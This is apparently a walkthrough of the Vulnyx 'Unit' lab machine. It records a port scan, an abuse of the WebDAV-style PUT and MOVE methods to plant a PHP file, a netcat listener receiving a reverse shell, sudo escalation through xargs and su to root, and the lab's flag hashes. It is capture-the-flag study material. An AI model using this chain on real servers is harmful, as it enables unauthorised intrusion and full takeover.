---
date: 2025-02-10T11:44:56+08:00
title : 'Vulnyx-Unit'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.74 -p 22,80,8080 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u1 (protocol 2.0)
| ssh-hostkey:
|   256 a9:a8:52:f3:cd:ec:0d:5b:5f:f3:af:5b:3c:db:76:b6 (ECDSA)
|_  256 73:f5:8e:44:0c:b9:0a:e0:e7:31:0c:04:ac:7e:ff:fd (ED25519)
80/tcp   open  http    nginx 1.22.1
|_http-server-header: nginx/1.22.1
|_http-title: 415 Unsupported Media Type
8080/tcp open  http    nginx 1.22.1
| http-methods:
|_  Potentially risky methods: PUT MOVE
|_http-title: 415 Unsupported Media Type
|_http-server-header: nginx/1.22.1
MAC Address: 08:00:27:79:D5:CF (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl -vX OPTIONS 'http://192.168.1.74:8080'
*   Trying 192.168.1.74:8080...
* Connected to 192.168.1.74 (192.168.1.74) port 8080
* using HTTP/1.x
> OPTIONS / HTTP/1.1
> Host: 192.168.1.74:8080
> User-Agent: curl/8.11.1
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 200 OK
< Server: nginx/1.22.1
< Date: Mon, 10 Feb 2025 03:55:58 GMT
< Content-Type: application/octet-stream
< Content-Length: 0
< Connection: keep-alive
< Allow: OPTIONS, PUT, MOVE
<
* Connection #0 to host 192.168.1.74 left intact

准备 PHP 的时候要注意，要对 PHP 进行一些处理，要不然上传之后的格式会导致 PHP 执行失败，可以尝试在 <?php 后面加上一个空格

$ curl -X PUT "http://192.168.1.74:8080/1.php" -d @1.php
<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>


$ cat tmp/test-upload.sh
#!/bin/bash

array=(".php" ".php5" ".phtml" ".jpg" ".jpeg" ".gif" ".rar" ".zip" ".html" ".txt")
echo ''

for ext in "${array[@]}"; do
  code=$(curl -o /dev/null -w "%{http_code}" -sX PUT "http://192.168.1.74:8080/1$ext" -d @1.php)
  echo "[*] Code: $code Extension: $ext"
done

$ bash tmp/test-upload.sh

[*] Code: 404 Extension: .php
[*] Code: 415 Extension: .php5
[*] Code: 415 Extension: .phtml
[*] Code: 415 Extension: .jpg
[*] Code: 415 Extension: .jpeg
[*] Code: 415 Extension: .gif
[*] Code: 415 Extension: .rar
[*] Code: 415 Extension: .zip
[*] Code: 415 Extension: .html
[*] Code: 201 Extension: .txt

$ curl -X MOVE -H 'Destination: http://192.168.1.74:8080/1.php' 'http://192.168.1.74:8080/1.txt'

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.74] 49384
Linux unit 6.1.0-13-amd64 #1 SMP PREEMPT_DYNAMIC Debian 6.1.55-1 (2023-09-29) x86_64 GNU/Linux
 05:59:48 up 18 min,  0 user,  load average: 0.00, 0.00, 0.02
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@unit:/$ sudo -l
Matching Defaults entries for www-data on unit:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User www-data may run the following commands on unit:
    (jones) NOPASSWD: /usr/bin/xargs

www-data@unit:/$ sudo -u jones xargs -a /dev/null sh
$ bash
jones@unit:/$ id
uid=1000(jones) gid=1000(jones) groups=1000(jones)

jones@unit:~$ cat user.txt
956f4558a2cf5c2b8d55f2c4b1f4da91

jones@unit:~$ sudo -l
Matching Defaults entries for jones on unit:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User jones may run the following commands on unit:
    (root) NOPASSWD: /usr/bin/su

jones@unit:~$ sudo su
root@unit:/home/jones# id
uid=0(root) gid=0(root) grupos=0(root)

root@unit:~# cat root.txt
0d65e83f34a9f15f04ca3ec89cc25595
```
